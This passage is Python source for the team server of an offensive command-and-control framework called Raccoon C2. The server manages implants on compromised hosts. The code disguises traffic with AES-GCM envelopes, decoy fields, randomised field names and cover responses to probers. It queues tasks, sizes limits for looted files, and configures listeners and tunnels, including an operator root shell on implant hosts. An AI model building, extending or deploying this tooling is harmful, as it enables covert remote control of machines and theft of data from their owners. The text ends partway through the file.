#!/usr/bin/env python3
"""
Raccoon C2 Team Server
Adapted from boku7/venom architecture, protocol-matched to the Raccoon beacon.
AES-256-GCM encrypted comms, catch-all routing for evasive URLs,
embedded operator GUI with TrashPandaPaws aesthetic.

Usage:
  python server.py --port 443 --ssl
  RACCOON_KEY=<base64-key> python server.py --port 8443

A key is required; there is no default and none is derived. Make one with:
  python3 -c "import os,base64; print(base64.b64encode(os.urandom(32)).decode())"

The key and the operator token are read from RACCOON_KEY and RACCOON_TOKEN, or
given as --key and --token, which win. Prefer the variables: the command line
is visible to every user in ps. The token is kept in <data dir>/operator-token.
"""

import argparse
import base64
import hmac
import http.client
import json
import logging
import os
import re
import secrets
import shlex
import shutil
import signal
import ssl
import subprocess
import tempfile
import threading
import time
import urllib.error
import urllib.request
import uuid
import socket
from datetime import datetime, timezone
from pathlib import Path
from typing import Optional

from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from flask import (Flask, request, jsonify, send_file, send_from_directory,
                   Response, abort)

# Only the exception, deliberately. See listeners/errors.py: importing the
# supervisor would load all three protocol parsers into this process, and
# keeping them out of it is the reason listeners are separate processes at
# all.
from software.c2.listeners.errors import SupervisorError

# The carrier supervisor's refusals, which this file turns into status
# codes the same way. Imported from the module that raises them rather
# than from a dedicated `errors.py`, unlike the line above: that split
# exists because `listeners/registry.py` pulls in the DNS parser, the
# QUIC reassembler and the hand-written SMB2 parser, and
# `gsocket/carrier.py` pulls in nothing but the standard library and
# `gsocket/config.py`. There is no parser here to keep out of this
# process, so a second one-class module would be ceremony.
from software.c2.gsocket.carrier import CarrierError

# The operator shell's server-side logic: the claim and its ownership
# record, the two tunnel tasks, and the bridge to the shell port. A module
# of its own because none of it is web-facing, and because `_log_event`
# living here is what keeps the dependency one-way -- see `opshell_queue`.
from software.c2 import opshell

# The second artifact shape. The templates live beside the startup hook
# in `stagers/` rather than here, because nothing in that package may
# import this one: `tools/build_interpreter_bundle.py` is its other
# consumer and has no business loading a web application.
from software.c2.stagers.stager import drop_list, render_stager
from werkzeug.exceptions import NotFound
from werkzeug.serving import generate_adhoc_ssl_context, make_server

try:
    from software.c2.beacon import (decode_key, persistence_name,
                                    SHELL_DEFAULT_COLS, SHELL_DEFAULT_ROWS)
except ImportError:
    # The container ships server.py and beacon.py side by side, not as a package.
    from beacon import (decode_key, persistence_name,
                        SHELL_DEFAULT_COLS, SHELL_DEFAULT_ROWS)

# The rescue record's format. Shared with the DNS listener; the beacon
# carries a copy, because the generator serves it as source text.
from . import dns_rescue

logger = logging.getLogger("raccoon.c2.server")


def server_banner() -> str:
    """The `Server:` header this team server sends, as a string.

    An https listener has to answer under the same one: it sits in front
    of this server and a different banner is a way to tell the two apart.
    A listener cannot work it out for itself -- it has no werkzeug to ask
    -- so it is passed in, and it is computed here rather than written
    down so that upgrading werkzeug moves both at once.

    Built the way `BaseHTTPRequestHandler.version_string` builds it:
    werkzeug's `BaseWSGIServer` sets `_server_version` to
    `f"Werkzeug/{importlib.metadata.version('werkzeug')}"`, its handler
    returns that as `server_version`, and the base class joins it to
    `sys_version` with a space.

    The version comes from the package metadata and not from
    `werkzeug.__version__`, which werkzeug 3 removed: reading it was an
    `AttributeError` the first time this ran. Held against a live response
    by `test_listener_console.py`, so the next change of shape is a
    failing test and not a listener that announces the wrong thing.
    """
    import importlib.metadata
    from http.server import BaseHTTPRequestHandler

    try:
        version = importlib.metadata.version("werkzeug")
    except importlib.metadata.PackageNotFoundError:
        # Nothing to be gained from a guess: an empty banner means the
        # listener sends no `Server` header, which is a smaller
        # difference than announcing a version this server does not.
        return ""
    return "Werkzeug/%s %s" % (version, BaseHTTPRequestHandler.sys_version)
server_log = logging.getLogger("raccoon.c2.events")
agent_log = logging.getLogger("raccoon.c2.agents")

# ── Shared constants (must match beacon.py) ──

_PAYLOAD_FIELDS = [
    "session_token", "auth_hash", "state_key", "nonce", "validation",
    "api_key", "request_token", "cipher_text", "payload_data", "signature",
    "trace_id", "correlation_id", "request_id", "transaction_id",
]

AGENT_NAMES = [
    "bandit", "burglar", "prowler", "scavenger", "ringtail",
    "masked", "nocturnal", "sneaky", "whiskers", "dumpster",
    "shadow", "lurker", "thief", "forager", "trickster",
    "rascal", "scamp", "pirate", "raider", "ghost",
]

import random as _rng


def _decoy_fields(n: int) -> dict:
    pool = {
        "cpu_pct": lambda: round(_rng.uniform(2, 90), 1),
        "mem_mb": lambda: _rng.randint(64, 8192),
        "disk_pct": lambda: round(_rng.uniform(10, 95), 1),
        "request_count": lambda: _rng.randint(100, 99999),
        "session_count": lambda: _rng.randint(1, 5000),
        "latency_ms": lambda: _rng.randint(1, 500),
        "cache_hit_pct": lambda: round(_rng.uniform(50, 99.9), 1),
        "thread_count": lambda: _rng.randint(4, 128),
    }
    keys = _rng.sample(list(pool.keys()), min(n, len(pool)))
    return {k: pool[k]() for k in keys}


# ── Crypto (mirrors beacon._encrypt / _decrypt) ──

class ServerCrypto:
    def __init__(self, key: bytes):
        self._key = key
        self._aesgcm = AESGCM(key)
        # The AES-GCM nonces of envelopes *this* object has decrypted.
        # Twelve random bytes per message, so a repeat is either a replay
        # of captured bytes or a nonce reuse, and both earn the same
        # refusal. A dict and not a set because insertion order is what
        # the bound is trimmed by.
        #
        # Per instance, not per module, and that is the second attempt: a
        # module-level cache refused a *second* ServerCrypto reading the
        # same envelope, which is what a test does when it checks what a
        # listener relayed -- and three tests said so. There is one of
        # these per server process, so the scope that protects the server
        # is the same either way, and this one does not punish anybody
        # else for holding the key.
        #
        # Only what was decrypted: caching what this object *encrypts*
        # would make it refuse its own replies. The two directions do not
        # share it.
        # nonce -> when it was first seen, by `time.monotonic`. Monotonic
        # and not `time.time`, unlike `auth_failures` beside it, because
        # this reading is only ever used as a duration: a wall clock
        # stepped backwards by NTP would make entries look younger than
        # they are, which is harmless, and stepped forward would evict
        # inside the window, which is the one failure this bound exists to
        # prevent.
        self.seen_envelopes: dict = {}
        # Said once per server, not once per envelope.
        self._ceiling_warned = False

    def encrypt(self, data: dict) -> str:
        plaintext = json.dumps(data, separators=(",", ":")).encode()
        nonce = os.urandom(12)
        ct = self._aesgcm.encrypt(nonce, plaintext, None)
        return base64.b64encode(nonce + ct).decode()

    def decrypt(self, b64: str) -> dict:
        raw = base64.b64decode(b64)
        nonce, ct = raw[:12], raw[12:]
        plaintext = self._aesgcm.decrypt(nonce, ct, None)
        # After the tag has verified, so a wrong key or a corrupted body
        # never reaches the cache -- otherwise anybody who could reach this
        # socket could fill it with garbage and push real nonces out.
        if nonce in self.seen_envelopes:
            # Raised rather than returned, because every caller already
            # treats a failed decrypt as "this was not a message": `unwrap`
            # moves on to the next field and `beacon_handler` answers the
            # cover response. So a replay is answered exactly as noise is,
            # which is what keeps this from telling a prober anything.
            raise ValueError("this envelope has already been seen")
        self.seen_envelopes[nonce] = time.monotonic()
        self._trim_seen()
        return json.loads(plaintext)

    def _trim_seen(self) -> None:
        """Past the count, but never inside the window -- see the constants.

        Insertion order is age order, so the oldest entry is the first
        key; a dict and not a set for exactly that reason.
        """
        now = time.monotonic()
        while len(self.seen_envelopes) > SEEN_ENVELOPES_MAX:
            oldest = next(iter(self.seen_envelopes))
            inside_window = (now - self.seen_envelopes[oldest]
                             < SEEN_ENVELOPES_MIN_SECONDS)
            if inside_window:
                if len(self.seen_envelopes) <= SEEN_ENVELOPES_HARD_MAX:
                    return
                if not self._ceiling_warned:
                    self._ceiling_warned = True
                    logger.warning(
                        "replay cache at its %d-entry ceiling: nonces are "
                        "being forgotten after %.1f h instead of the %.1f h "
                        "window, so a captured envelope replayed past that "
                        "is accepted again. More traffic than this ceiling "
                        "was sized for -- see Known limits.",
                        SEEN_ENVELOPES_HARD_MAX,
                        (now - self.seen_envelopes[oldest]) / 3600.0,
                        SEEN_ENVELOPES_MIN_SECONDS / 3600.0)
            self.seen_envelopes.pop(oldest)

    def unwrap(self, body: dict) -> Optional[dict]:
        for field in _PAYLOAD_FIELDS:
            if field in body:
                try:
                    return self.decrypt(body[field])
                except Exception:
                    continue
        for v in body.values():
            if isinstance(v, str) and len(v) > 32:
                try:
                    return self.decrypt(v)
                except Exception:
                    continue
        return None

    def wrap(self, data: dict) -> dict:
        encrypted = self.encrypt(data)
        field = _rng.choice(_PAYLOAD_FIELDS)
        payload = {field: encrypted}
        payload.update(_decoy_fields(_rng.randint(3, 7)))
        return dict(sorted(payload.items()))


def load_sequence_floors(data_dir) -> None:
    """Read the floors a previous process recorded, or start empty.

    The entry this closes said "the cache and the counter are both per
    running server: a restart forgets them". For the **cache** that is
    harmless -- it is a bound, and a fresh bound is a fresh fortnight. For
    the counter it is a hole: an implant's own number keeps climbing while
    the server is down, so a forgotten floor accepts every number below
    the implant's current one. This is the half the server can close
    alone, because the place to write it is the operator's data directory
    and not a target's disk.

    Every value is checked rather than trusted. The file sits in a
    directory an operator edits, `bool` is an `int` in Python, and a float
    or a string would compare in ways that are not a floor -- so a shape
    that is not a whole positive number is dropped and said, which is the
    opposite of the failure that would matter: a bogus *high* floor would
    silently refuse a healthy implant for ever.
    """
    global _sequence_floor_file
    _sequence_floor_file = Path(data_dir) / SEQUENCE_FLOOR_FILE
    agent_sequences.clear()
    if not _sequence_floor_file.exists():
        return
    try:
        held = json.loads(_sequence_floor_file.read_text())
    except (OSError, ValueError) as exc:
        logger.warning(
            "replay floor file %s could not be read (%s); starting with no "
            "floors, so a captured envelope is refused by the nonce cache "
            "until each agent's next check-in records one again",
            _sequence_floor_file, exc)
        return
    if not isinstance(held, dict):
        logger.warning(
            "replay floor file %s does not hold an object; starting with no "
            "floors", _sequence_floor_file)
        return
    dropped = []
    for key, value in held.items():
        if (isinstance(key, str) and key.strip()
                and not isinstance(value, bool) and isinstance(value, int)
                and 1 <= value <= 2 ** 53):
            agent_sequences[key] = value
        else:
            dropped.append(key)
    if dropped:
        logger.warning(
            "replay floor file %s held %d entr%s that is not a floor (%s); "
            "dropped rather than trusted -- a bogus high floor would refuse "
            "a healthy implant for ever",
            _sequence_floor_file, len(dropped),
            "y" if len(dropped) == 1 else "ies",
            ", ".join(sorted(map(str, dropped))[:5]))


def _save_sequence_floors() -> None:
    """Write the floors, atomically, or say why not.

    Called when a floor advances rather than on a timer: the value of a
    floor is that it is never behind what the server has already
    accepted, and a floor written later than the envelope it came from is
    a floor that a crash can leave behind.
    """
    path = _sequence_floor_file
    if path is None:
        return
    try:
        tmp = str(path) + ".new"
        handle = os.open(tmp, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
        try:
            os.write(handle, json.dumps(agent_sequences).encode())
        finally:
            os.close(handle)
        os.replace(tmp, str(path))
    except OSError as exc:
        logger.warning(
            "replay floors could not be written to %s (%s); this server's "
            "floors are in memory only, so a restart would accept a "
            "captured envelope again until each agent's next check-in",
            path, exc)


def sequence_refused(payload: dict) -> bool:
    """True when this payload's `seq` has already been used or is not one.

    The counter the nonce cache could not be. That cache refuses the same
    *bytes* twice and is bounded, so a byte-identical envelope replayed
    past the bound is accepted again -- and a key holder can re-encrypt
    the same payload, which the cache cannot see at all. This refuses the
    *payload*, by a number that only goes up, and needs nothing
    remembered per message.

    **Opt-in, and the test for it is `"seq" not in payload`** rather than
    a falsy check: a build that keeps no identity sends no `seq` and is
    read exactly as before, while a `seq` of `None` is a field somebody
    put there and is refused like any other shape that is not a counter.

    Every shape that is not a whole counter is refused rather than
    compared, because the field is reachable by anyone holding the key.
    `bool` is excluded explicitly: `True` is an `int` in Python and would
    otherwise read as 1. The ceiling is `2 ** 53`, where a JSON number
    stops being exact in the readers on the other side of this wire.

    Keyed by the agent id, or by the implant id when there is not one yet
    -- otherwise `register`, the one action that creates state, would be
    the one action the counter could not protect.
    """
    if "seq" not in payload:
        return False
    seq = payload.get("seq")
    if isinstance(seq, bool) or not isinstance(seq, int):
        return True
    if seq < 1 or seq > 2 ** 53:
        return True
    key = payload.get("agent_id") or payload.get("id")
    if not isinstance(key, str) or not key.strip():
        # A counter with nothing to count for cannot be compared, and
        # accepting it would make an empty id a way past this.
        return True
    key = key.strip()
    highest = agent_sequences.get(key)
    if highest is not None and seq <= highest:
        return True
    agent_sequences[key] = seq
    while len(agent_sequences) > AGENT_SEQUENCES_MAX:
        agent_sequences.pop(next(iter(agent_sequences)))
    _save_sequence_floors()
    return False


# ── Data store ──

agents: dict[str, dict] = {}
task_queues: dict[str, list] = {}
results: dict[str, dict] = {}
# task id -> when it went out. `dispatches` and not `dispatched`, because
# `api_dns_tasking` has a local of that name holding one task's tasking, and
# two readable things with one name in one file is a trap.
# Read by /api/tasks/<id> so that "still in the
# queue" and "delivered, and on DNS you will never hear about it" stop being
# the same answer. Kept here rather than on the history entry: seven places
# in the operator page and three in this file read a history status of
# "pending" to mean "in flight", and marking it dispatched would have made
# all ten read a delivered task as finished with no output.
#
# Not persisted, on purpose, which matches `results` beside it -- a record
# that outlived the results it is read with would answer "dispatched" for a
# task whose result the restart had forgotten.
dispatches: dict[str, str] = {}
# remote address -> timestamps of recent wrong operator tokens. Module
# state beside `agents`, with the same lifetime and the same reason: the
# requests that feed it arrive on separate threads. Cleared by a correct
# token for that address.
auth_failures: dict = {}
# agent key -> the highest `seq` that key has been seen with. Module state
# beside `agents`, with the same lifetime: a restart forgets it, as it
# forgets `results` and the nonce cache, and for the same reason -- a
# record that outlived what it is read with would refuse a fresh implant's
# first check-in after a restart.
#
# **Opt-in.** A payload with no `seq` never reaches this, so a build that
# keeps no identity file is read exactly as it was. That is what let the
# counter be added without touching a single existing test.
agent_sequences: dict = {}
history: dict[str, list] = {}
scan_store: dict[str, list] = {}
event_log: list[dict] = []
_pending_gists: dict[str, dict] = {}
_active_c2_profile: dict = {}
_active_c2_profile_source: str = ""
_name_counter = 0

TASK_LANES = ("operator", "agent")
# The largest request body the server will read, derived from the beacon's
# own ceilings rather than picked: `_exec_download` refuses a single file
# over 10 MiB and `_exec_loot` a zip over 50 MiB. 50 MiB of zip is 66.7 MiB
# of base64 inside the JSON, and the JSON is encrypted and base64'd again,
# so about 89 MiB is the largest body a beacon can legitimately produce.
# 128 MiB leaves room for the envelope's decoy fields and for an operator
# upload of comparable size, and still refuses a body that was sent to be
# read into memory. A cap *below* the beacon's ceilings would be worse than
# none: it would fail only on the engagement that collected something big.
MAX_BODY_BYTES = 128 * 1024 * 1024
# Wrong operator tokens, per remote address. Sixty in a row all answered
# 401 as fast as they could be sent.
AUTH_FAILURE_LIMIT = 10
AUTH_FAILURE_WINDOW = 60.0
# How many addresses are remembered. One list per address on a route
# anybody can reach, so it is trimmed; without this the lockout would be a
# way to grow a dict instead of a way to stop guessing.
AUTH_FAILURE_ADDRESSES = 1024
# How many dispatch records are kept. One dict per delivered task on a route
# a beacon reaches as often as it likes, so it is trimmed oldest-first;
# `results` has the same exposure and no cap, which is a finding of its own
# and not one this is going to add a second instance of.
DISPATCHES_MAX = 500
# How many agent keys the sequence record holds. One int per key on a
# route anybody can reach, so it is trimmed oldest-first like
# `auth_failures`; without this the counter would be a way to grow a dict
# instead of a way to refuse a replay. A fleet larger than this loses the
# oldest key's floor, which costs that key its counter and nothing else --
# the nonce cache still stands under it.
AGENT_SEQUENCES_MAX = 1024
# Where the sequence floors are written down, under the server's own data
# directory. Its own file and not `state.json`, because that one holds the
# whole state and is written on the result and scan paths only -- floors in
# it would persist *sometimes*, which is a promise this could not keep.
SEQUENCE_FLOOR_FILE = "replay-floors.json"
# Set by `create_app`. None means "nothing to write to", which is what
# keeps every test that calls `sequence_refused` directly untouched.
_sequence_floor_file: Optional[Path] = None
# How many decrypted envelopes are remembered, so a captured one cannot be
# replayed. Three numbers, because one was not enough to say what is
# promised.
#
# `MAX` is the soft bound: below it nothing is trimmed at all. The old
# defence of it on its own was that trimming oldest-first makes a count
# bound an age bound measured in traffic -- 4096 envelopes at the shipped
# 300-second interval being "roughly a fortnight". That is *one beacon's*
# arithmetic. This cache is per server, every agent feeds the same one,
# and every result is an envelope too, so the time it really covers is
# that fortnight divided by the fleet and by how busy it is: sixteen
# implants each carrying a result back are covered for about ten hours.
#
# So `MIN_SECONDS` is a retention **floor** -- derived, not picked: it is
# the figure the count bound was believed to deliver, now delivered
# whatever the fleet size. An entry past `MAX` is trimmed only once it is
# also older than this.
#
# The direction matters more than the number. Age here only ever
# *protects* an entry; it never evicts one. An expiry would have been the
# weakening an earlier version of the Known limits entry rightly warned
# about -- it would drop a nonce a quiet server was still holding -- while
# a floor makes this cache a superset of the old one at every moment, for
# every entry. `test_replay.py` proves that against the policy it
# replaces rather than asserting it.
#
# `HARD_MAX` is the memory ceiling that keeps the floor from being a way to
# grow a dict. Sixteen times the count bound, which is the number that
# matters: it is what the window is worth when it cannot be held in full,
# so the cover is never worse than sixteen times what the count bound gave
# on its own. Filled the way `decrypt` fills it, that ceiling measured
# 9.86 MiB resident -- 157 bytes an entry, three identical readings -- and
# holds the whole fortnight for sixteen beacons that carry nothing back,
# or eight whose every check-in brings a result. Past it the ceiling wins,
# the window is not held, and the server says so once.
#
# An earlier version of this comment said 12 MiB, extrapolated from a
# 200 000-entry reading at 185 bytes. Extrapolating across a dict's resize
# steps is not measuring: at the ceiling itself it is 157.
SEEN_ENVELOPES_MAX = 4096
SEEN_ENVELOPES_MIN_SECONDS = SEEN_ENVELOPES_MAX * 300
SEEN_ENVELOPES_HARD_MAX = 65536
BATCH_MAX = 8
TOOL_RUNS_MAX = 50
TOOL_OUTPUT_MAX = 65536


def _clean_caps(payload: dict) -> list:
    # Only a list counts: `"batch" in "batch-ish"` would be a substring match.
    caps = payload.get("caps")
    return [c for c in caps if isinstance(c, str)] if isinstance(caps, list) else []


def _json_object() -> dict:
    """The operator request's JSON body as a dict, or a 400 if it is not one.

    `get_json(silent=True)` turns only JSON that does not parse into None.
    The crash was a *truthy* non-object: `[1]`, `"x"` and `7` parse, got
    past `or {}`, and met `.get`, which answered 500. Those are refused.
    Anything falsy -- an absent or unparseable body, but also `[]`, `0`,
    `""` and `false` -- still means `{}`, the meaning `or {}` always gave
    it; refusing those would be a validation change, not a crash fix.

    What `{}` then means is the route's own business, and for eleven of
    the twelve it is something an operator asked for: a refusal naming
    what is missing, an empty answer, or -- on the shell's `open` -- the
    device they had already designated.
    `/api/server/c2-profile/push` is the exception and the
    only one of the twelve whose effect reaches every agent: it read a
    body with no scope in it as "every agent in the fleet", so an empty
    `{}` queued a `reconfig` on every implant. It no longer does -- it
    refuses a body that names neither `agent_ids` nor `all: true`, and
    the reason is written beside its own scope check. No other route of
    the twelve acts on the fleet; each one acts on this server, one
    device, one session, or an artifact it hands back.
    """
    body = request.get_json(silent=True)
    if not body:
        return {}
    if not isinstance(body, dict):
        refusal = jsonify({"error": "the request body must be a JSON object"})
        refusal.status_code = 400
        abort(refusal)
    return body


def _as_text(data) -> str:
    if data is None:
        return ""
    if isinstance(data, bytes):
        return data.decode("utf-8", errors="replace")
    return data


def _assign_name() -> str:
    global _name_counter
    name = AGENT_NAMES[_name_counter % len(AGENT_NAMES)]
    idx = _name_counter // len(AGENT_NAMES)
    _name_counter += 1
    return f"raccoon-{name}-{idx}" if idx > 0 else f"raccoon-{name}"


def _now() -> str:
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def _setup_file_logging(data_dir: Path):
    log_dir = data_dir / "logs"
    log_dir.mkdir(parents=True, exist_ok=True)

    fmt = logging.Formatter("%(asctime)s  %(message)s", datefmt="%Y-%m-%d %H:%M:%S")

    srv_handler = logging.FileHandler(log_dir / "server.log", encoding="utf-8")
    srv_handler.setFormatter(fmt)
    server_log.addHandler(srv_handler)
    server_log.setLevel(logging.INFO)

    agt_handler = logging.FileHandler(log_dir / "agents.log", encoding="utf-8")
    agt_handler.setFormatter(fmt)
    agent_log.addHandler(agt_handler)
    agent_log.setLevel(logging.INFO)


def _log_event(category: str, message: str, agent_id: str = "",
               details: Optional[dict] = None):
    entry = {
        "ts": _now(),
        "cat": category,
        "msg": message,
        "agent": agent_id,
    }
    if details:
        entry["details"] = details
    event_log.append(entry)
    if len(event_log) > 5000:
        del event_log[:1000]

    if agent_id:
        agent_log.info("[%s] [%s] %s", agent_id, category, message)
    server_log.info("[%s] %s%s", category, message,
                    f" (agent={agent_id})" if agent_id else "")


def _save_state(data_dir: Path):
    state = {
        "agents": agents,
        "history": history,
        "scan_store": scan_store,
        "name_counter": _name_counter,
    }
    (data_dir / "state.json").write_text(json.dumps(state, indent=2))


# ── The operator's own listeners ──
#
# `configs/raccoon.yaml` holds the deployment's listeners: hand-written,
# half documentation, and never written to by this software -- a machine
# rewrite would hand that file back without a single comment. Listeners an
# operator creates in the console go here instead, beside `state.json` and
# `replay-floors.json`, in exactly the shape a `c2.listeners` entry takes
# so that the two halves can be validated by one call.
LISTENER_STORE_FILE = "listeners.json"

# The name of the row that stands for the team server's own beacon socket.
# It is in the console's table because an inventory that claims to show
# every way a beacon can arrive has to show the way almost every beacon
# does arrive -- but it is not a listener: no process to start or stop, and
# its port comes from `--port` at launch. Reserved, so a created listener
# cannot take the name and leave two rows that mean different things.
BEACON_SOCKET_ROW = "this-server"

# The `c2.listeners` entries this server was started with, kept so that a
# create can be validated against them without re-reading the file: the
# file may have changed since, and validating against a different set than
# the running server has is how a console accepts what the next start
# refuses.
yaml_listener_entries = []

# Every entry `specs_from` accepted, in the shape it accepted it. The
# create route validates a new listener against this rather than against
# the raw store: the store may hold an entry an older version wrote, and a
# create refused because of somebody else's broken row would be a refusal
# an operator cannot act on.
accepted_listener_entries = []

# name -> "yaml" | "console", filled in by `specs_from`. The console shows
# it, because which half a listener came from is the difference between
# one that a restart keeps without this file and one that does not.
listener_origin = {}

# name -> why it did not come up at boot. A start that never produced a
# child leaves the supervisor reporting "configured, not started", which
# is true and says nothing; this is what the console puts beside it.
listener_boot_failures = {}


# ── The operator's own tunnel server ──
#
# One per deployment, categorically: one implant-facing port, one port
# table, one key store. So unlike the listeners these two halves cannot
# both be live, and the deployment's own file wins -- the console says
# which one is running rather than quietly losing to the other.
TUNNEL_STORE_FILE = "tunnel-server.json"

# "yaml" | "console" | "", filled in by `tunnel_block_from`. The console
# shows it: which half is live decides what a restart keeps without this
# file, and where an operator goes to change it.
tunnel_origin = {"origin": ""}

# The deployment's own block, as `tunnel_block_from` last read it, the
# way `yaml_listener_entries` holds the listeners'. The create route
# needs it and `tunnel_origin` cannot answer for it: origin says which
# half is *live*, and a deployment whose YAML block is broken has no live
# half and still has a file that owns this object.
yaml_tunnel_block = {}

# Why it did not come up at boot, if it did not. A start that never
# produced a child leaves the supervisor reporting "configured, not
# started", which is true and says nothing.
tunnel_boot_failure = {}

# Why the stored block is not running, when there is one and it is not.
# Logged as well, but a log is not where an operator looks: with this
# empty the console said "No tunnel server yet" over a file that exists,
# refused Create because one existed, and refused Remove because the
# answer said none did. Found by a reviewer on 2026-12-02.
tunnel_store_refusal = {}

# What the console may not write, and why. The shell port range is a root
# shell on the implant host: `configs/raccoon.yaml` carries the warning,
# the absence of the range IS the switch, and `docs/TUNNEL.md` promises
# that a missing range is reported as the reason rather than fixed behind
# the operator's back. So the console reports it and the store may not
# carry it -- a hand edit that put one there would open that port because
# a file in the data directory said so.
TUNNEL_SHELL_KEYS = ("shell_port_first", "shell_port_last",
                     "shell_transcript_dir")

# Said to the operator who asked for one, and quoted into the warning the
# boot pass logs. One sentence in one place, because it is a promise
# `docs/TUNNEL.md` makes in those words and two copies of it would drift.
_TUNNEL_SHELL_REFUSAL = (
    "%s cannot be set from here: a shell port range opens a root shell on "
    "the implant host, and it is switched on by writing it into the "
    "c2.tunnel_server block of raccoon.yaml and nowhere else. A missing "
    "range is reported as the reason, not fixed behind your back.")


def load_stored_tunnel(data_dir, warn=True) -> dict:
    """The tunnel server block the console wrote, or `{}`.

    Never raises, for the reason `load_stored_listeners` does not: a file
    this server wrote, a file an older version wrote and a file somebody
    edited by hand all reach this function, and the worst outcome
    available is a team server that will not start because a convenience
    file is malformed.

    `warn=False` for the callers that run on every request. The answer
    `/api/server/tunnel` builds reports whether a file is there, and a
    console left open asks that every two seconds -- so an unreadable
    file wrote one warning per poll per open tab into a log it belongs in
    once. Found by a reviewer on 2026-12-02.
    """
    def complain(message, *args):
        if warn:
            logger.warning(message, *args)

    path = Path(data_dir) / TUNNEL_STORE_FILE
    try:
        raw = path.read_text()
    except FileNotFoundError:
        return {}
    except OSError as exc:
        complain("%s could not be read (%s); the tunnel server created in "
                 "the console is not in this server's inventory",
                 TUNNEL_STORE_FILE, exc)
        return {}
    try:
        block = json.loads(raw)
    except ValueError as exc:
        complain("%s is not readable as JSON (%s); the tunnel server "
                 "created in the console is not in this server's inventory",
                 TUNNEL_STORE_FILE, exc)
        return {}
    if not isinstance(block, dict):
        complain("%s holds %s, not a block of settings; the tunnel server "
                 "created in the console is not in this server's inventory",
                 TUNNEL_STORE_FILE, type(block).__name__)
        return {}
    return block


def save_stored_tunnel(data_dir, block: dict) -> None:
    """Write the console's tunnel server, atomically, owner-readable only.

    The shape `_save_sequence_floors` and `save_stored_listeners` use: a
    temporary file in the same directory at 0600, then `os.replace`.
    """
    path = Path(data_dir) / TUNNEL_STORE_FILE
    tmp = str(path) + ".new"
    handle = os.open(tmp, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
    try:
        os.write(handle, json.dumps(dict(block), indent=2).encode())
    finally:
        os.close(handle)
    os.replace(tmp, str(path))


def tunnel_block_from(config, stored, strict=False):
    """The validated tunnel server block this deployment should run, or None.

    One validator for both halves -- `tunnel_server_config`, the same
    call the next start runs -- so what the console accepts the next
    start accepts, and a refusal is the validator's own sentence with the
    field named.

    The two halves are not treated alike on failure, and the asymmetry is
    the point. A broken block in `configs/raccoon.yaml` raises: the
    deployment asked for a tunnel server and did not get one, and the
    symptom of one that was silently not configured is an endpoint that
    never appears -- which four unrelated faults also produce. A broken
    block in the store is a warning and a drop: it is a convenience file
    and nobody should be locked out of their own team server by one.

    `strict` turns that forgiveness off for the operator who just pressed
    Create, the way `api_listener_create` runs the registry strictly over
    the entry it was handed: a block that will be dropped with a warning
    is the right answer at boot and the wrong one to a request, which is
    owed the validator's sentence rather than a silent nothing.
    """
    from software.c2.tunnel.supervisor import tunnel_server_config

    from_yaml = tunnel_server_config(config)
    yaml_tunnel_block.clear()
    if from_yaml is not None:
        yaml_tunnel_block.update(from_yaml)
        tunnel_origin["origin"] = "yaml"
        return from_yaml

    if not stored:
        tunnel_origin["origin"] = ""
        return None

    present = [key for key in TUNNEL_SHELL_KEYS if stored.get(key)]
    if present:
        refusal = _TUNNEL_SHELL_REFUSAL % ", ".join(present)
        if strict:
            raise ValueError(refusal)
        logger.warning("%s: %s The stored tunnel server is not in this "
                       "server's inventory", TUNNEL_STORE_FILE, refusal)
        tunnel_store_refusal["detail"] = refusal
        tunnel_origin["origin"] = ""
        return None

    tunnel_store_refusal.pop("detail", None)
    try:
        # `enabled` forced on, because in the store it does not mean what
        # it means in the YAML. There it is the switch -- a block ships
        # `enabled: false` so that reading the file changes nothing. Here
        # the *existence* of the file is the switch, because the operator
        # created this object on purpose, and `enabled` records whether
        # it was serving when the server stopped. Without this, a tunnel
        # server created and not yet started would vanish from the
        # console at the next restart with its block still on disk.
        block = tunnel_server_config(
            {"c2": {"tunnel_server": dict(stored, enabled=True)}})
    except ValueError as exc:
        if strict:
            raise
        logger.warning("the tunnel server in %s was refused and is not in "
                       "this server's inventory: %s",
                       TUNNEL_STORE_FILE, exc)
        tunnel_store_refusal["detail"] = str(exc)
        tunnel_origin["origin"] = ""
        return None
    tunnel_origin["origin"] = "console" if block is not None else ""
    return block


def start_stored_tunnel(supervisor, stored):
    """Start the console's tunnel server if it was serving. The refusal, or None.

    Nothing in this project started a tunnel server by itself before
    2026-12-02, so this is the whole of the new behaviour: a block the
    console wrote `enabled: true` into was serving when the server
    stopped, and comes back serving.

    The refusal is returned rather than raised. A port taken at boot is
    the likeliest failure of this pass, and one unbindable tunnel server
    must not keep an operator out of their own team server -- so the
    caller logs what comes back and serves anyway.
    """
    from software.c2.listeners.errors import SupervisorError

    if not isinstance(stored, dict) or not stored.get("enabled"):
        return None
    if supervisor is None:
        return None
    if tunnel_origin.get("origin") != "console":
        # The deployment's own block is live, so this supervisor is the
        # file's and not the store's -- and a YAML block binds nothing at
        # boot, which is what it has always done and what
        # `docs/TUNNEL.md` states. An operator who created a tunnel
        # server in the console and later wrote a `c2.tunnel_server`
        # block has both halves on disk, and without this check the
        # leftover file spoke for the file's server. Found by a reviewer
        # on 2026-12-02.
        return None
    try:
        supervisor.start()
    except SupervisorError as exc:
        refusal = ("the tunnel server was serving when this server last "
                   "ran and did not come up: %s" % exc)
        tunnel_boot_failure["detail"] = refusal
        _log_event("STARTUP", refusal)
        return refusal
    tunnel_boot_failure.pop("detail", None)
    return None


def load_stored_listeners(data_dir: Path) -> list:
    """The console's listener entries, or `[]`.

    Never raises. A file this server wrote, a file an older version wrote,
    and a file somebody edited by hand all reach this function, and the
    worst outcome available is a team server that refuses to start
    because a convenience file is malformed. So anything unreadable is a
    warning naming the file, and an empty list.
    """
    path = Path(data_dir) / LISTENER_STORE_FILE
    try:
        raw = path.read_text()
    except FileNotFoundError:
        return []
    except OSError as exc:
        logger.warning("%s could not be read (%s); the listeners created in "
                       "the console are not in this server's inventory",
                       LISTENER_STORE_FILE, exc)
        return []
    try:
        entries = json.loads(raw)
    except ValueError as exc:
        logger.warning("%s is not readable as JSON (%s); the listeners "
                       "created in the console are not in this server's "
                       "inventory", LISTENER_STORE_FILE, exc)
        return []
    if not isinstance(entries, list):
        logger.warning("%s holds %s, not a list of listeners; the listeners "
                       "created in the console are not in this server's "
                       "inventory", LISTENER_STORE_FILE,
                       type(entries).__name__)
        return []
